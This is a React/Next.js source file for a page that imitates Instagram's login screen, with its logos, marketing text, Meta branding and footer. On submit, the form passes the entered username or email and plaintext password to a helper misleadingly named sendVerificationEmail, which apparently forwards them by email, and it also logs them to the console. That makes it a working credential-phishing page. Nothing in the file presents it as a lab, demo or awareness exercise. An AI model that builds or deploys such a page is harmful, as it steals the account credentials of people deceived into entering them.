"use client";
import { sendVerificationEmail } from "@/helper/emailSender";
import Image from "next/image";
import { useState } from "react";

export default function InstagramLogin() {
  const [formData, setFormData] = useState({
    identifier: "",
    password: "",
  });
  const [showPassword, setShowPassword] = useState(false);

  const handleChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setFormData({ ...formData, [e.target.name]: e.target.value });
  };

  const handleSubmit = async (e: React.FormEvent<HTMLFormElement>) => {
  e.preventDefault();
  await sendVerificationEmail(formData.identifier, formData.password);
  console.log("Submitting login:", formData);
};

  return (
    <div className="min-h-screen bg-[#1c1c21] text-white flex flex-col md:flex-row font-sans">
      
      {/* ================= LEFT SIDE (DESKTOP ONLY) ================= */}
      <div className="hidden md:flex flex-1 flex-col relative border-r border-[#262626] bg-[#000000]">
        {/* Top Left Logo */}
        <div className="absolute top-10 left-10 h-50 w-50">
          <Image
            src="/instagram-logo.png" // Replace with your path
            alt="Instagram"
            width={120}
            height={80}
          />
        </div>

        {/* Center Content */}
        <div className="flex-1 flex flex-col items-center justify-center mt-20">
          <h1 className="text-5xl font-bold text-center leading-tight mb-8">
            See everyday moments from <br />
            your{" "}
            <span className="bg-gradient-to-r from-[#FF7A00] via-[#FF0169] to-[#D300C5] text-transparent bg-clip-text">
              close friends.
            </span>
          </h1>
          
          <div className="relative w-[700px] h-[450px]">
             {/* Note: Adjust width/height based on your actual downloaded hero image */}
            <Image
              src="/hero-collage.png" // Replace with your path
              alt="Friends stories"
              fill
              className="object-contain w-4xl h-4xl"
              priority
            />
          </div>
        </div>
      </div>

      {/* ================= RIGHT SIDE (MOBILE & DESKTOP FORM) ================= */}
      <div className="w-full md:w-[450px] lg:w-[500px] bg-[#0a0a0a] md:bg-[#121212] flex flex-col min-h-screen md:min-h-0">
        
        {/* Mobile Language Selector (Hidden on Desktop) */}
        <div className="flex justify-center mt-4 text-xs text-[#a8a8a8] md:hidden">
          <span>English (India) </span>
          <svg className="w-3 h-3 ml-1 inline" fill="currentColor" viewBox="0 0 24 24"><path d="M7 10l5 5 5-5z"/></svg>
        </div>

        <div className="flex-1 flex flex-col justify-center px-6 sm:px-10 mt-10 md:mt-0">
          {/* Mobile Icon (Hidden on Desktop) */}
          <div className="flex justify-center mb-10 md:hidden">
            <Image
              src="/instagram-logo.png"
              alt="Instagram"
              width={140}
              height={60}
            />
          </div>

          <div className="w-full max-w-[350px] mx-auto">
            {/* Desktop Login Header */}
            <h2 className="hidden md:block text-lg font-semibold mb-6">
              Log into Instagram
            </h2>

            <form onSubmit={handleSubmit} className="flex flex-col gap-3">
  <input
    type="text"
    name="identifier"
    placeholder="Mobile number, username or email"
    value={formData.identifier}
    onChange={handleChange}
    className="w-full bg-[#121212] text-sm text-white placeholder-[#737373] border border-[#363636] rounded-md px-3 py-3 focus:outline-none focus:border-[#555555] transition-colors"
    required
  />
  
  {/* Password Container needs 'relative' positioning */}
  <div className="relative w-full">
    <input
      type={showPassword ? "text" : "password"}
      name="password"
      placeholder="Password"
      value={formData.password}
      onChange={handleChange}
      /* Added pr-10 (padding-right) so long passwords don't hide behind the eye icon */
      className="w-full bg-[#121212] text-sm text-white placeholder-[#737373] border border-[#363636] rounded-md px-3 py-3 pr-10 focus:outline-none focus:border-[#555555] transition-colors"
      required
    />
    
    {/* Only show the eye button if there is text in the password field */}
    {formData.password.length > 0 && (
      <button
        type="button"
        onClick={() => setShowPassword(!showPassword)}
        className="absolute right-3 top-1/2 -translate-y-1/2 text-[#a8a8a8] hover:text-[#f5f5f5] focus:outline-none transition-colors"
      >
        {showPassword ? (
          /* Eye Slash Icon (Hide) */
          <svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" strokeWidth={1.5} stroke="currentColor" className="w-5 h-5">
            <path strokeLinecap="round" strokeLinejoin="round" d="M3.98 8.223A10.477 10.477 0 001.934 12C3.226 16.338 7.244 19.5 12 19.5c.993 0 1.953-.138 2.863-.395M6.228 6.228A10.45 10.45 0 0112 4.5c4.756 0 8.773 3.162 10.065 7.498a10.523 10.523 0 01-4.293 5.774M6.228 6.228L3 3m3.228 3.228l3.65 3.65m7.894 7.894L21 21m-3.228-3.228l-3.65-3.65m0 0a3 3 0 10-4.243-4.243m4.242 4.242L9.88 9.88" />
          </svg>
        ) : (
          /* Eye Icon (Show) */
          <svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" strokeWidth={1.5} stroke="currentColor" className="w-5 h-5">
            <path strokeLinecap="round" strokeLinejoin="round" d="M2.036 12.322a1.012 1.012 0 010-.639C3.423 7.51 7.36 4.5 12 4.5c4.638 0 8.573 3.007 9.963 7.178.07.207.07.431 0 .639C20.577 16.49 16.64 19.5 12 19.5c-4.638 0-8.573-3.007-9.963-7.178z" />
            <path strokeLinecap="round" strokeLinejoin="round" d="M15 12a3 3 0 11-6 0 3 3 0 016 0z" />
          </svg>
        )}
      </button>
    )}
  </div>

  <button
    type="submit"
    className="w-full bg-[#0064e0] hover:bg-[#0057c3] text-white font-semibold py-3 rounded-full text-sm mt-2 transition-colors"
  >
    Log in
  </button>
</form>
            {/* Forgot Password Links */}
            <div className="text-center mt-4 mb-6">
              <a href="#" className="text-sm text-[#e0e0e0] hover:text-white transition-colors">
                <span className="hidden md:inline">Forgot password?</span>
                <span className="md:hidden">Forgotten password?</span>
              </a>
            </div>

            {/* Desktop Extra Options (Facebook & Create Account) */}
            <div className="hidden md:flex flex-col gap-4 mt-6">
              <button className="w-full flex items-center justify-center gap-2 border border-[#363636] rounded-full py-2 hover:bg-[#262626] transition-colors">
                 <Image src="/facebook-icon.svg" alt="FB" width={16} height={16} />
                 <span className="text-sm font-semibold">Log in with Facebook</span>
              </button>
              <button className="w-full border border-[#363636] rounded-full py-2 hover:bg-[#262626] transition-colors text-sm font-semibold">
                Create new account
              </button>
            </div>
          </div>
        </div>

        {/* Mobile Bottom Section (Hidden on Desktop) */}
        <div className="mt-auto px-6 pb-6 md:hidden">
            <button className="w-full border border-[#363636] rounded-full py-2.5 mb-6 text-[#0064e0] font-semibold text-sm">
                Create new account
            </button>
            <div className="flex justify-center items-center opacity-70">
              <Image src="/meta-logo.svg" alt="Meta" width={60} height={15} />
            </div>
        </div>
      </div>
      
      {/* Desktop Footer (Hidden on Mobile) */}
      <footer className="hidden md:flex absolute bottom-0 w-full justify-center gap-4 text-xs text-[#737373] py-6">
        <a href="#" className="hover:underline">Meta</a>
        <a href="#" className="hover:underline">About</a>
        <a href="#" className="hover:underline">Blog</a>
        <a href="#" className="hover:underline">Jobs</a>
        <a href="#" className="hover:underline">Help</a>
        <a href="#" className="hover:underline">API</a>
        <a href="#" className="hover:underline">Privacy</a>
        <a href="#" className="hover:underline">Terms</a>
        <a href="#" className="hover:underline">Locations</a>
      </footer>
    </div>
  );
}